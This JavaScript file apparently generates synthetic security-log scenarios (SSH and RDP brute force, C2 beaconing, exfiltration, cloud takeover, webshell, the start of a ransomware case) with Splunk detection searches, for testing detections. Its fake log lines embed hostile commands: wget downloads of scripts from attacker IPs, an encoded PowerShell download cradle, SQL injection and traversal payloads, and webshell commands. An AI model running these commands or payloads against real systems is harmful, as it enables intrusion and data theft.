'use strict';
// Correlated attack scenarios. Unlike the random generators in generators.js, every scenario
// tells one story: the same attacker IP / victim account / hosts show up across several
// sourcetypes in a believable order, so security detections (and correlation searches) have
// something real to find. Events carry their own timestamps (HEC "time" + the same time in the
// log text), so a scenario can be back-dated.
const { CATALOG } = require('./generators');
const INV = require('./inventory');

const BY_TYPE = {};
for (const e of CATALOG) BY_TYPE[e.sourcetype] = e;

// ---------------------------------------------------------------- helpers
function rng(seed) {                       // mulberry32: deterministic when --seed is given
  let a = (seed >>> 0) || (Math.random() * 2 ** 32) >>> 0;
  return () => {
    a = (a + 0x6d2b79f5) >>> 0;
    let t = a;
    t = Math.imul(t ^ (t >>> 15), t | 1);
    t ^= t + Math.imul(t ^ (t >>> 7), t | 61);
    return ((t ^ (t >>> 14)) >>> 0) / 4294967296;
  };
}
const pad = (n, w = 2) => String(n).padStart(w, '0');
const MON = ['Jan', 'Feb', 'Mar', 'Apr', 'May', 'Jun', 'Jul', 'Aug', 'Sep', 'Oct', 'Nov', 'Dec'];
const DAY = ['Sun', 'Mon', 'Tue', 'Wed', 'Thu', 'Fri', 'Sat'];
const fmt = (ms) => new Date(ms).toISOString().replace('T', ' ').replace('Z', '');      // 2026-12-09 06:28:51.459
const iso = (ms) => new Date(ms).toISOString();
const clf = (ms) => { const d = new Date(ms); return `${pad(d.getUTCDate())}/${MON[d.getUTCMonth()]}/${d.getUTCFullYear()}:${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())} +0000`; };
const errTs = (ms) => { const d = new Date(ms); return `${DAY[d.getUTCDay()]} ${MON[d.getUTCMonth()]} ${pad(d.getUTCDate())} ${pad(d.getUTCHours())}:${pad(d.getUTCMinutes())}:${pad(d.getUTCSeconds())}.${pad(d.getUTCMilliseconds(), 3)}000 ${d.getUTCFullYear()}`; };
const b64u16 = (s) => Buffer.from(s, 'utf16le').toString('base64');

function makeCtx(opts) {
  const r = rng(opts.seed);
  const int = (a, b) => Math.floor(r() * (b - a + 1)) + a;
  const pick = (arr) => arr[Math.floor(r() * arr.length)];
  const hex = (n) => [...Array(n)].map(() => int(0, 15).toString(16)).join('');
  const uuid = () => `${hex(8)}-${hex(4)}-${hex(4)}-${hex(4)}-${hex(12)}`;
  const ATTACKERS = ['185.220.101.34', '45.155.205.233', '91.240.118.172', '193.32.162.157', '103.145.13.21', '194.26.135.88', '5.188.62.76'];
  const people = INV.identities.filter((i) => i.type === 'user' && i.bunit !== 'IT');
  const admins = INV.identities.filter((i) => i.type === 'admin');
  const person = pick(people);
  const myWs = INV.ws(person.username);
  const admin = pick(admins); const adminWs = INV.ws(admin.owner);
  const server = INV.host(pick(['WIN-FS01', 'WIN-APP02', 'WIN-DB01']));
  const linux = INV.host(pick(['web-prod-01', 'jump-01', 'db-primary-01', 'bastion-01']));
  const ctx = {
    r, int, pick, hex, uuid, indexOverride: opts.index || '',
    attacker: pick(ATTACKERS),
    user: person.username, identity: person,
    workstation: myWs.nt_host, wsIp: myWs.ip, internalIp: myWs.ip, otherIp: myWs.ip,
    server: server.nt_host, serverIp: server.ip,
    linuxHost: linux.nt_host, linuxIp: linux.ip,
    adminUser: admin.username, adminWs: adminWs.nt_host, adminWsIp: adminWs.ip,
    firewall: 'fw-ext-01',
    corp: 'company.com',
  };
  ctx.ev = (sourcetype, host, t, event) => {
    const c = BY_TYPE[sourcetype];
    if (!c) throw new Error(`scenario references unknown sourcetype ${sourcetype}`);
    return { index: ctx.indexOverride || c.index, sourcetype, host, source: c.name, event, time: t / 1000 };
  };
  return ctx;
}

// Windows security event in the same "key=value" shape the built-in template uses.
function win(ctx, t, host, code, keywords, fields) {
  const kv = Object.entries(fields).map(([k, v]) => `${k}=${v}`).join(' ');
  return ctx.ev('WinEventLog:Security', host, t, `${fmt(t)} EventCode=${code} ComputerName=${host} Keywords=${keywords} ${kv}`);
}
const asaConn = (ctx, t, src, sp, dst, dp, id) =>
  ctx.ev('cisco:asa', ctx.firewall, t, `${fmt(t)} ${ctx.firewall} %ASA-6-302013: Built inbound TCP connection ${id} for outside:${src}/${sp} (${src}/${sp}) to inside:${dst}/${dp} (${dst}/${dp})`);
const asaTear = (ctx, t, src, sp, dst, dp, id, dur, bytes) =>
  ctx.ev('cisco:asa', ctx.firewall, t, `${fmt(t)} ${ctx.firewall} %ASA-6-302014: Teardown TCP connection ${id} for outside:${src}/${sp} to inside:${dst}/${dp} duration ${dur} bytes ${bytes} TCP FINs`);

// ---------------------------------------------------------------- scenarios
// Each: { name, title, mitre, durationMs, detect: [{name, spl}], build(ctx, t0) -> events }
const SCENARIOS = [];
const add = (s) => SCENARIOS.push(s);

add({
  name: 'ssh_bruteforce',
  title: 'SSH brute force then successful root login and sudo',
  mitre: 'T1110.001 Password Guessing, T1078 Valid Accounts',
  durationMs: 4 * 60e3,
  detect: [
    { name: 'Many failed SSH logins from one source', spl: 'index=linux sourcetype=linux_secure "Failed password" | rex "from (?<src_ip>\\d+\\.\\d+\\.\\d+\\.\\d+) port" | bin _time span=5m | stats count dc(user) as users by _time, src_ip, host | where count>=10' },
    { name: 'Failures followed by a success from the same IP (compromise)', spl: 'index=linux sourcetype=linux_secure ("Failed password" OR "Accepted password") | rex "(?<result>Failed|Accepted) password for (invalid user )?(?<user>\\S+) from (?<src_ip>\\S+)" | stats count(eval(result="Failed")) as failed count(eval(result="Accepted")) as ok by src_ip, host | where failed>=10 AND ok>=1' },
  ],
  build(c, t0) {
    const ev = []; const host = c.linuxHost; let t = t0;
    const names = ['admin', 'oracle', 'test', 'ubuntu', 'postgres', 'git', 'deploy', 'user', 'ftpuser', 'root'];
    for (let i = 0; i < 45; i++) {
      t += c.int(900, 3500);
      const u = names[i % names.length];
      const inv = u === 'root' ? '' : 'invalid user ';
      const port = c.int(30000, 60000);
      ev.push(c.ev('linux_secure', host, t, `${fmt(t)} ${host} sshd[${c.int(2000, 40000)}]: Failed password for ${inv}${u} from ${c.attacker} port ${port} ssh2`));
      if (i % 9 === 0) ev.push(asaConn(c, t, c.attacker, port, c.linuxIp, 22, c.int(100000, 900000)));
    }
    t += 4000; const port = c.int(30000, 60000), pid = c.int(2000, 40000);
    ev.push(c.ev('linux_secure', host, t, `${fmt(t)} ${host} sshd[${pid}]: Accepted password for root from ${c.attacker} port ${port} ssh2`));
    ev.push(c.ev('linux:audit', host, t, `type=USER_LOGIN msg=audit(${(t / 1000).toFixed(3)}:${c.int(1000, 9000)}): pid=${pid} uid=0 auid=0 ses=${c.int(1, 99)} msg='op=login id=0 exe="/usr/sbin/sshd" hostname=? addr=${c.attacker} terminal=ssh res=success'`));
    t += 20000;
    ev.push(c.ev('linux_secure', host, t, `${fmt(t)} ${host} sudo:     root : TTY=pts/0 ; PWD=/root ; USER=root ; COMMAND=/usr/bin/wget http://${c.attacker}/x.sh -O /tmp/x.sh`));
    ev.push(c.ev('linux:audit', host, t, `type=EXECVE msg=audit(${(t / 1000).toFixed(3)}:${c.int(1000, 9000)}): argc=4 a0="wget" a1="http://${c.attacker}/x.sh" a2="-O" a3="/tmp/x.sh"`));
    t += 8000;
    ev.push(c.ev('linux:audit', host, t, `type=EXECVE msg=audit(${(t / 1000).toFixed(3)}:${c.int(1000, 9000)}): argc=3 a0="chmod" a1="+x" a2="/tmp/x.sh"`));
    return ev;
  },
});

add({
  name: 'rdp_bruteforce_persistence',
  title: 'RDP password spray, logon, encoded PowerShell, new admin account, scheduled task',
  mitre: 'T1110.003 Password Spraying, T1021.001 RDP, T1059.001 PowerShell, T1136.001 Create Account, T1053.005 Scheduled Task',
  durationMs: 12 * 60e3,
  detect: [
    { name: 'Password spray / brute force (4625 from one IP)', spl: 'index=windows sourcetype="WinEventLog:Security" EventCode=4625 | bin _time span=10m | stats count dc(TargetUserName) as users by _time, IpAddress, ComputerName | where count>=15' },
    { name: 'Failed logons then a successful RDP logon from the same IP', spl: 'index=windows sourcetype="WinEventLog:Security" (EventCode=4625 OR (EventCode=4624 LogonType=10)) | stats count(eval(EventCode=4625)) as failed count(eval(EventCode=4624)) as ok by IpAddress, ComputerName | where failed>=10 AND ok>=1' },
    { name: 'Encoded PowerShell command line', spl: 'index=windows sourcetype="WinEventLog:Security" EventCode=4688 CommandLine="*-enc*" | table _time ComputerName SubjectUserName ParentProcessName CommandLine' },
    { name: 'New local user added to Administrators', spl: 'index=windows sourcetype="WinEventLog:Security" (EventCode=4720 OR EventCode=4732) | transaction ComputerName maxspan=15m | search EventCode=4720 EventCode=4732' },
  ],
  build(c, t0) {
    const ev = []; const host = c.server; let t = t0; const dom = 'CORP';
    const sprayUsers = ['administrator', 'admin', 'svc_sql', 'backup', 'helpdesk', 'jsmith', 'mlopez', c.user];
    for (let i = 0; i < 60; i++) {
      t += c.int(800, 4000);
      ev.push(win(c, t, host, 4625, 'Audit_Failure', { SubjectUserSid: 'S-1-0-0', TargetUserName: sprayUsers[i % sprayUsers.length], TargetDomainName: dom, FailureReason: 'Wrong password', Status: '0xC000006D', SubStatus: '0xC000006A', LogonType: 10, LogonTypeName: 'RemoteInteractive', IpAddress: c.attacker, IpPort: c.int(30000, 60000), WorkstationName: 'kali' }));
      if (i % 12 === 0) ev.push(ctxDeny(c, t, c.attacker, c.serverIp, 3389));
    }
    t += 5000;
    ev.push(win(c, t, host, 4624, 'Audit_Success', { TargetUserName: c.user, TargetDomainName: dom, LogonType: 10, LogonTypeName: 'RemoteInteractive', IpAddress: c.attacker, IpPort: c.int(30000, 60000), WorkstationName: 'kali', AuthenticationPackageName: 'Negotiate' }));
    ev.push(win(c, t + 200, host, 4672, 'Audit_Success', { SubjectUserName: c.user, SubjectDomainName: dom, PrivilegeList: 'SeDebugPrivilege SeTakeOwnershipPrivilege SeBackupPrivilege' }));
    t += 40000;
    const cmd = `IEX (New-Object Net.WebClient).DownloadString('http://${c.attacker}/a.ps1')`;
    ev.push(win(c, t, host, 4688, 'Audit_Success', { SubjectUserName: c.user, SubjectDomainName: dom, NewProcessName: 'C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe', ParentProcessName: 'C:\\Windows\\System32\\cmd.exe', CommandLine: `"powershell.exe -nop -w hidden -enc ${b64u16(cmd)}"` }));
    t += 60000;
    ev.push(win(c, t, host, 4720, 'Audit_Success', { SubjectUserName: c.user, SubjectDomainName: dom, TargetUserName: 'svc_backup2', TargetDomainName: host }));
    t += 3000;
    ev.push(win(c, t, host, 4732, 'Audit_Success', { SubjectUserName: c.user, SubjectDomainName: dom, MemberName: `CN=svc_backup2,CN=Users`, TargetUserName: 'Administrators', TargetDomainName: 'Builtin' }));
    t += 45000;
    ev.push(win(c, t, host, 4698, 'Audit_Success', { SubjectUserName: c.user, SubjectDomainName: dom, TaskName: '\\Microsoft\\Windows\\UpdateOrchestrator\\SyncHelper', TaskContent: `powershell.exe -nop -w hidden -enc ${b64u16(cmd)}` }));
    return ev;
  },
});
function ctxDeny(c, t, src, dst, dp) {
  return c.ev('cisco:asa', c.firewall, t, `${fmt(t)} ${c.firewall} %ASA-4-106023: Deny tcp src outside:${src}/${c.int(30000, 60000)} dst inside:${dst}/${dp} by access-group "outside_in" [0x0, 0x0]`);
}

add({
  name: 'c2_beaconing',
  title: 'Malware beaconing to a rare domain at a fixed interval (DNS + proxy + EDR)',
  mitre: 'T1071.001 Web Protocols, T1568.002 DGA, T1573 Encrypted Channel',
  durationMs: 70 * 60e3,
  detect: [
    { name: 'Fixed-interval connections to one domain (beacon)', spl: 'index=proxy sourcetype=squid | rex "^\\S+\\s+\\d+\\s+(?<client>\\S+)\\s+\\S+/\\d+\\s+\\d+\\s+CONNECT\\s+(?<dest>[^:\\s]+)" | where isnotnull(dest) | sort 0 _time | streamstats current=f last(_time) as prev by client, dest | eval delta=_time-prev | stats count avg(delta) as avg_delta stdev(delta) as sd_delta by client, dest | where count>=20 AND sd_delta<avg_delta*0.25' },
    { name: 'Burst of NXDOMAIN for random-looking domains (DGA)', spl: 'index=dns sourcetype=microsoft:dns "NXDOMAIN" | rex "Rcv (?<client>\\S+) .*?(?<qtype>A|AAAA|TXT)\\s+(?<domain>\\S+) ->" | eval dlen=len(domain) | stats count dc(domain) as domains avg(dlen) as avg_len by client | where domains>=15 AND avg_len>14' },
    { name: 'Process spawned from Office/Public folder making outbound connections (EDR)', spl: 'index=edr sourcetype="crowdstrike:falcon:json" EventType=NetworkConnectIP4 FilePath="*\\\\Users\\\\Public*" | stats count dc(RemotePort) by ComputerName, FileName, RemoteAddressIP4' },
  ],
  build(c, t0) {
    const ev = []; const host = c.workstation; const dc = 'WIN-DC02';
    const rand = () => [...Array(c.int(11, 15))].map(() => 'abcdefghijklmnopqrstuvwxyz0123456789'[c.int(0, 35)]).join('');
    const c2 = `${rand()}.update-cdn-sync.net`; const c2ip = c.attacker; const user = c.user;
    // initial execution
    ev.push(c.ev('crowdstrike:falcon:json', host, t0, JSON.stringify({ EventType: 'ProcessRollup2', timestamp: t0, ComputerName: host, UserName: user, FileName: 'svchost32.exe', FilePath: 'C:\\Users\\Public\\Downloads', CommandLine: 'svchost32.exe -k netsvc', ParentBaseFileName: 'WINWORD.EXE', MD5HashData: c.hex(32), SHA256HashData: c.hex(64), SourceProcessId: c.int(1000, 60000), TargetProcessId: c.int(1000, 60000), SourceIpAddress: c.internalIp })));
    // DGA fallback noise at start
    let t = t0 + 2000;
    for (let i = 0; i < 25; i++) {
      t += c.int(300, 1500);
      ev.push(dnsEv(c, t, dc, c.internalIp, 'A', `${rand()}.com`, 'NXDOMAIN'));
    }
    // beacon every 60s +-5s for ~65 min
    for (let i = 0; i < 64; i++) {
      t = t0 + 30000 + i * 60000 + c.int(-5000, 5000);
      const sp = c.int(30000, 60000);
      ev.push(dnsEv(c, t, dc, c.internalIp, 'A', c2, 'NOERROR'));
      ev.push(c.ev('squid', 'proxy-01', t + 120, `${((t + 120) / 1000).toFixed(3)}      ${c.int(180, 260)} ${c.internalIp} TCP_TUNNEL/200 ${c.int(1190, 1260)} CONNECT ${c2}:443 ${user} HIER_DIRECT/${c2ip} -`));
      ev.push(c.ev('crowdstrike:falcon:json', host, t + 200, JSON.stringify({ EventType: 'NetworkConnectIP4', timestamp: t + 200, ComputerName: host, UserName: user, FileName: 'svchost32.exe', FilePath: 'C:\\Users\\Public\\Downloads', LocalAddressIP4: c.internalIp, RemoteAddressIP4: c2ip, RemotePort: 443, DomainName: c2 })));
      if (i % 8 === 0) ev.push(asaTear(c, t + 600, c.internalIp, sp, c2ip, 443, c.int(100000, 900000), '0:00:01', c.int(1190, 1260)));
    }
    return ev;
  },
});
function dnsEv(c, t, dc, client, qtype, domain, rcode) {
  return c.ev('microsoft:dns', dc, t, `${fmt(t)} ${dc} DNS-Server ${c.int(100, 999)} PACKET  ${c.int(1000, 9999)}  UDP Rcv ${client} ${c.hex(4)} Q  [1 D 0 A 1] ${qtype}  ${domain} -> ${rcode} `);
}

add({
  name: 'data_exfiltration',
  title: 'Bulk SharePoint download, archive creation, large upload to a file-sharing site',
  mitre: 'T1530 Data from Cloud Storage, T1560.001 Archive via Utility, T1567.002 Exfil to Cloud Storage',
  durationMs: 25 * 60e3,
  detect: [
    { name: 'Mass file download by one user (O365)', spl: 'index=o365 sourcetype="o365:management:activity" Operation=FileDownloaded | bin _time span=10m | stats count dc(ObjectId) as files by _time, UserId, ClientIP | where files>=40' },
    { name: 'Large outbound transfer to one external host (ASA)', spl: 'index=network sourcetype="cisco:asa" "Teardown TCP connection" | rex "for outside:(?<src>[^/]+)/\\d+ to inside:(?<dst>[^/]+)/(?<dport>\\d+) duration (?<dur>\\S+) bytes (?<bytes>\\d+)" | where bytes>100000000 | stats sum(bytes) as total_bytes by src, dst' },
    { name: 'Large POST/CONNECT to file-sharing sites (proxy)', spl: 'index=proxy sourcetype=squid (mega.nz OR anonfiles OR transfer.sh OR file.io) | rex "^\\S+\\s+\\d+\\s+(?<client>\\S+)\\s+\\S+/(?<status>\\d+)\\s+(?<bytes>\\d+)\\s+(?<method>\\S+)\\s+(?<url>\\S+)" | stats sum(bytes) as bytes count by client, url | where bytes>50000000' },
    { name: 'Archive tool run on a workstation (4688)', spl: 'index=windows sourcetype="WinEventLog:Security" EventCode=4688 (NewProcessName="*7z.exe" OR NewProcessName="*rar.exe") CommandLine="*-p*" | table _time ComputerName SubjectUserName CommandLine' },
  ],
  build(c, t0) {
    const ev = []; const user = c.user; const upn = `${user}@company.onmicrosoft.com`; let t = t0;
    const ip = c.attacker;
    const files = ['Budget_2026.xlsx', 'Payroll_Q3.csv', 'Customer_List.xlsx', 'M&A_Targets.pptx', 'Source_Code.zip', 'VPN_Configs.docx', 'Contracts_Master.pdf', 'Salaries.xlsx'];
    for (let i = 0; i < 90; i++) {
      t += c.int(1500, 6000);
      const f = `${files[i % files.length].replace(/(\.[^.]+)$/, `_${pad(i + 1)}$1`)}`;
      ev.push(c.ev('o365:management:activity', 'o365', t, JSON.stringify({ CreationTime: iso(t), Id: c.uuid(), Operation: 'FileDownloaded', OrganizationId: c.uuid(), RecordType: 6, ResultStatus: 'Succeeded', UserKey: c.uuid(), UserType: 0, Version: 1, Workload: 'SharePoint', ClientIP: ip, UserId: upn, ObjectId: `https://company.sharepoint.com/sites/Finance/Shared Documents/${f}`, SourceFileName: f, SiteUrl: 'https://company.sharepoint.com/sites/Finance/', UserAgent: 'python-requests/2.31.0' })));
    }
    t += 60000;
    ev.push(win(c, t, c.workstation, 4688, 'Audit_Success', { SubjectUserName: user, SubjectDomainName: 'CORP', NewProcessName: 'C:\\Program Files\\7-Zip\\7z.exe', ParentProcessName: 'C:\\Windows\\System32\\cmd.exe', CommandLine: '"7z.exe a -tzip -pS3cr3t! C:\\Users\\Public\\data.zip C:\\Users\\Shared\\Finance\\*"' }));
    t += 120000;
    const sp = c.int(30000, 60000), id = c.int(100000, 900000), bytes = c.int(900, 1500) * 1048576;
    ev.push(asaConn(c, t, ip, sp, c.internalIp, 443, id));
    ev.push(asaTear(c, t + 9 * 60000, ip, sp, c.internalIp, 443, id, '0:09:00', bytes));
    ev.push(c.ev('squid', 'proxy-01', t + 60000, `${((t + 60000) / 1000).toFixed(3)}  ${c.int(300000, 540000)} ${c.internalIp} TCP_MISS/200 ${c.int(300, 900) * 1048576} POST https://transfer.sh/data.zip ${user} HIER_DIRECT/${ip} application/octet-stream`));
    ev.push(c.ev('squid', 'proxy-01', t + 70000, `${((t + 70000) / 1000).toFixed(3)}  ${c.int(300000, 540000)} ${c.internalIp} TCP_TUNNEL/200 ${c.int(200, 600) * 1048576} CONNECT mega.nz:443 ${user} HIER_DIRECT/${ip} -`));
    return ev;
  },
});

add({
  name: 'cloud_account_takeover',
  title: 'Okta/Entra password spray, impossible travel, mailbox rule, AWS privilege escalation, CloudTrail disabled',
  mitre: 'T1110.003, T1078.004 Cloud Accounts, T1114.003 Mail Forwarding Rule, T1098 Account Manipulation, T1562.008 Disable Cloud Logs',
  durationMs: 30 * 60e3,
  detect: [
    { name: 'Okta: many failures then success from a new country', spl: 'index=identity sourcetype="OktaIM2:log" eventType="user.session.start" | stats count(eval(\'outcome.result\'="FAILURE")) as failed count(eval(\'outcome.result\'="SUCCESS")) as ok values(\'client.geographicalContext.country\') as countries by actor.alternateId, client.ipAddress | where failed>=5 AND ok>=1' },
    { name: 'Impossible travel (two countries in 1h)', spl: 'index=identity sourcetype="OktaIM2:log" eventType="user.session.start" \'outcome.result\'=SUCCESS | stats dc(\'client.geographicalContext.country\') as countries values(\'client.geographicalContext.country\') as where_from by actor.alternateId | where countries>1' },
    { name: 'Exchange inbox rule forwarding externally', spl: 'index=o365 sourcetype="o365:management:activity" Operation=New-InboxRule | search "ForwardTo" OR "RedirectTo" | table _time UserId ClientIP Parameters{}.Value' },
    { name: 'AWS: admin policy attached then CloudTrail stopped', spl: 'index=aws sourcetype=aws:cloudtrail (eventName=AttachUserPolicy OR eventName=StopLogging OR eventName=DeleteTrail OR eventName=CreateAccessKey) | stats values(eventName) as actions min(_time) as first by sourceIPAddress, userIdentity.userName | where mvcount(actions)>=2' },
  ],
  build(c, t0) {
    const ev = []; const user = c.user; const upn = `${user}@company.com`; const ip = c.attacker; const homeIp = `203.0.113.${c.int(10, 200)}`; let t = t0;
    const okta = (tt, type, result, reason, ipAddr, country, city, extra) => c.ev('OktaIM2:log', 'okta', tt, JSON.stringify(Object.assign({
      eventType: type, displayMessage: type, severity: result === 'FAILURE' ? 'WARN' : 'INFO', published: iso(tt), uuid: c.uuid(),
      outcome: { result, reason: reason || null },
      actor: { id: '00u' + c.hex(17), type: 'User', alternateId: upn, displayName: user },
      client: { ipAddress: ipAddr, geographicalContext: { city, country }, userAgent: { rawUserAgent: 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/121.0', browser: 'CHROME', os: 'Windows 10' }, zone: 'null' },
      authenticationContext: { authenticationProvider: 'OKTA_AUTHENTICATION_PROVIDER', credentialType: 'PASSWORD' },
      securityContext: { isProxy: ipAddr === ip, isp: ipAddr === ip ? 'tor-exit' : 'comcast' },
    }, extra || {})));
    ev.push(okta(t - 20 * 60000, 'user.session.start', 'SUCCESS', null, homeIp, 'US', 'New York'));      // normal login earlier
    const aad = (tt, code, desc, ipAddr, loc) => c.ev('azure:aad:signin', 'azure-ad', tt, JSON.stringify({ time: iso(tt), operationName: 'Sign-in activity', category: 'SignInLogs', resultType: String(code), resultDescription: desc, callerIpAddress: ipAddr, correlationId: c.uuid(), properties: { id: c.uuid(), createdDateTime: iso(tt), userDisplayName: user, userPrincipalName: upn, ipAddress: ipAddr, location: loc, appDisplayName: 'Office 365 Exchange Online', status: { errorCode: code, failureReason: desc }, riskLevelDuringSignIn: code === 0 ? 'high' : 'none', clientAppUsed: 'Browser' } }));
    for (let i = 0; i < 12; i++) {
      t += c.int(2000, 7000);
      ev.push(okta(t, 'user.session.start', 'FAILURE', 'INVALID_CREDENTIALS', ip, 'RU', 'Moscow'));
      ev.push(aad(t + 400, 50126, 'Invalid username or password', ip, 'Moscow, RU'));
    }
    t += 8000;
    ev.push(okta(t, 'user.session.start', 'SUCCESS', null, ip, 'RU', 'Moscow'));
    ev.push(aad(t + 300, 0, 'Success', ip, 'Moscow, RU'));
    t += 30000;
    ev.push(okta(t, 'user.mfa.factor.deactivate', 'SUCCESS', null, ip, 'RU', 'Moscow'));
    t += 60000;
    ev.push(c.ev('o365:management:activity', 'o365', t, JSON.stringify({ CreationTime: iso(t), Id: c.uuid(), Operation: 'New-InboxRule', OrganizationId: c.uuid(), RecordType: 1, ResultStatus: 'True', UserKey: c.uuid(), UserType: 0, Version: 1, Workload: 'Exchange', ClientIP: ip, UserId: upn, Parameters: [{ Name: 'ForwardTo', Value: `drop-${c.hex(5)}@protonmail.com` }, { Name: 'DeleteMessage', Value: 'True' }, { Name: 'Name', Value: '.' }] })));
    // AWS
    const acct = '123456789012'; const ct = (tt, src, name, req, extra) => c.ev('aws:cloudtrail', 'cloudtrail', tt, JSON.stringify(Object.assign({
      eventVersion: '1.09', userIdentity: { type: 'IAMUser', principalId: 'AIDA' + c.hex(16).toUpperCase(), arn: `arn:aws:iam::${acct}:user/${user}`, accountId: acct, accessKeyId: 'AKIA' + c.hex(16).toUpperCase(), userName: user },
      eventTime: iso(tt), eventSource: src, eventName: name, awsRegion: 'us-east-1', sourceIPAddress: ip, userAgent: 'aws-cli/2.15.0', requestParameters: req || null, responseElements: null, requestID: c.uuid(), eventID: c.uuid(), readOnly: false, eventType: 'AwsApiCall', recipientAccountId: acct,
    }, extra || {})));
    t += 120000;
    ev.push(ct(t, 'signin.amazonaws.com', 'ConsoleLogin', null, { eventType: 'AwsConsoleSignIn', responseElements: { ConsoleLogin: 'Success' }, additionalEventData: { MFAUsed: 'No', LoginTo: 'https://console.aws.amazon.com/console/home', MobileVersion: 'No' } }));
    t += 45000; ev.push(ct(t, 'iam.amazonaws.com', 'CreateAccessKey', { userName: user }));
    t += 30000; ev.push(ct(t, 'iam.amazonaws.com', 'AttachUserPolicy', { userName: user, policyArn: 'arn:aws:iam::aws:policy/AdministratorAccess' }));
    t += 60000; ev.push(ct(t, 'cloudtrail.amazonaws.com', 'StopLogging', { name: 'management-events' }));
    for (let i = 0; i < 8; i++) { t += c.int(2000, 9000); ev.push(ct(t, 's3.amazonaws.com', 'GetObject', { bucketName: 'company-backups', key: `db/dump-${pad(i + 1)}.sql.gz` }, { readOnly: true })); }
    return ev;
  },
});

add({
  name: 'web_attack_webshell',
  title: 'Web scanning, SQL injection, path traversal, webshell upload and command execution',
  mitre: 'T1595 Active Scanning, T1190 Exploit Public-Facing App, T1505.003 Web Shell',
  durationMs: 15 * 60e3,
  detect: [
    { name: 'Scanner: many 404s from one IP', spl: 'index=web sourcetype=access_combined status=404 | bin _time span=5m | stats count dc(uri_path) as paths by _time, clientip | where count>=20' },
    { name: 'SQLi / traversal patterns in requests', spl: 'index=web sourcetype=access_combined (("UNION" AND "SELECT") OR "OR 1=1" OR "../../" OR "etc/passwd" OR "%27") | stats count values(uri) as examples by clientip' },
    { name: 'POST upload then GET of the same script returning 200 (webshell)', spl: 'index=web sourcetype=access_combined (method=POST OR method=GET) uri_path="*/uploads/*.php" status=200 | stats values(method) as methods count by clientip, uri_path | where mvcount(methods)>1' },
    { name: 'Web server user spawning shells (auditd)', spl: 'index=linux sourcetype=linux:audit type=EXECVE (a0="id" OR a0="whoami" OR a0="sh" OR a0="curl" OR a0="wget") | search auid=33 OR uid=33' },
  ],
  build(c, t0) {
    const ev = []; const host = 'web-prod-01'; let t = t0; const ip = c.attacker;
    const ua = 'Mozilla/5.0 (compatible; Nmap Scripting Engine)'; const ua2 = 'sqlmap/1.7.11#stable (https://sqlmap.org)';
    const req = (tt, method, uri, status, size, agent) => ev.push(c.ev('access_combined', host, tt, `${ip} - - [${clf(tt)}] "${method} ${uri} HTTP/1.1" ${status} ${size} "-" "${agent || ua}"`));
    const scan = ['/wp-admin/', '/.env', '/phpmyadmin/', '/admin/', '/.git/config', '/server-status', '/backup.zip', '/config.php.bak', '/xmlrpc.php', '/manager/html', '/actuator/env', '/login.php'];
    for (let i = 0; i < 48; i++) { t += c.int(100, 700); req(t, 'GET', scan[i % scan.length] + (i > 11 ? `?r=${i}` : ''), 404, c.int(200, 600)); }
    const sqli = ["/products.php?id=1'", "/products.php?id=1' OR 1=1--", "/products.php?id=1 UNION SELECT username,password FROM users--", "/search.php?q=%27%20OR%20%271%27%3D%271", "/products.php?id=1;SELECT SLEEP(5)--"];
    for (let i = 0; i < 25; i++) {
      t += c.int(300, 1500); const u = sqli[i % sqli.length];
      req(t, 'GET', u, i % 6 === 5 ? 500 : 200, c.int(500, 9000), ua2);
      if (i % 5 === 0) ev.push(c.ev('apache:error', host, t, `[${errTs(t)}] [security2:error] [pid ${c.int(1000, 9999)}] [client ${ip}:${c.int(30000, 60000)}] ModSecurity: Warning. detected SQLi using libinjection. [msg "SQL Injection Attack Detected via libinjection"] [uri "${u.split('?')[0]}"]`));
    }
    for (const u of ['/download.php?file=../../../../etc/passwd', '/download.php?file=....//....//etc/shadow']) { t += 900; req(t, 'GET', u, 200, 1873); }
    t += 4000; req(t, 'POST', '/uploads/upload.php', 200, 312);
    ev.push(c.ev('apache:error', host, t, `[${errTs(t)}] [php:warn] [pid ${c.int(1000, 9999)}] [client ${ip}:${c.int(30000, 60000)}] PHP Warning:  move_uploaded_file(): file shell.php stored in /var/www/html/uploads/`));
    t += 5000; req(t, 'GET', '/uploads/shell.php?cmd=id', 200, 54);
    ev.push(c.ev('linux:audit', host, t, `type=EXECVE msg=audit(${(t / 1000).toFixed(3)}:${c.int(1000, 9000)}): argc=1 a0="id" auid=33 uid=33`));
    t += 6000; req(t, 'GET', '/uploads/shell.php?cmd=cat+/etc/passwd', 200, 1873);
    ev.push(c.ev('linux:audit', host, t, `type=EXECVE msg=audit(${(t / 1000).toFixed(3)}:${c.int(1000, 9000)}): argc=2 a0="cat" a1="/etc/passwd" auid=33 uid=33`));
    t += 9000; req(t, 'GET', `/uploads/shell.php?cmd=wget+http://${ip}/rev.sh`, 200, 12);
    ev.push(c.ev('linux:audit', host, t, `type=EXECVE msg=audit(${(t / 1000).toFixed(3)}:${c.int(1000, 9000)}): argc=2 a0="wget" a1="http://${ip}/rev.sh" auid=33 uid=33`));
    return ev;
  },
});

add({
  name: 'ransomware',
  pivot: (c) => c.server,
  prep(c) { c.riskUser = c.adminUser; c.riskHost = c.server; },                 // internal-only story: correlate on the victim server, not an external IP
  title: 'Lateral movement via PsExec service, shadow copy deletion, mass encryption, EDR/Defender alerts',
  mitre: 'T1021.002 SMB/Admin Shares, T1569.002 Service Execution, T1490 Inhibit System Recovery, T1486 Data Encrypted for Impact',
  durationMs: 10 * 60e3,
  detect: [
    { name: 'Shadow copy / backup deletion commands', spl: 'index=windows sourcetype="WinEventLog:Security" EventCode=4688 (CommandLine="*vssadmin*delete*shadows*" OR CommandLine="*wbadmin*delete*catalog*" OR CommandLine="*bcdedit*recoveryenabled*no*") | table _time ComputerName SubjectUserName CommandLine' },
    { name: 'New service installed with a remote-exec name (PsExec)', spl: 'index=windows sourcetype="WinEventLog:System" EventCode=7045 (ServiceName="PSEXESVC" OR ImagePath="*\\\\ADMIN$*") | table _time ComputerName ServiceName ImagePath' },
    { name: 'Mass file writes with a ransomware extension (EDR)', spl: 'index=edr sourcetype="crowdstrike:falcon:json" EventType=PeFileWritten OR EventType=FileWritten TargetFileName="*.locked" | bin _time span=1m | stats count by _time, ComputerName | where count>=30' },
    { name: 'Defender/EDR critical ransomware alert', spl: 'index=edr sourcetype="ms:defender:atp" severity=Critical title="*ansomware*" | table _time computerDnsName title category relatedUser.userName' },
  ],
  build(c, t0) {
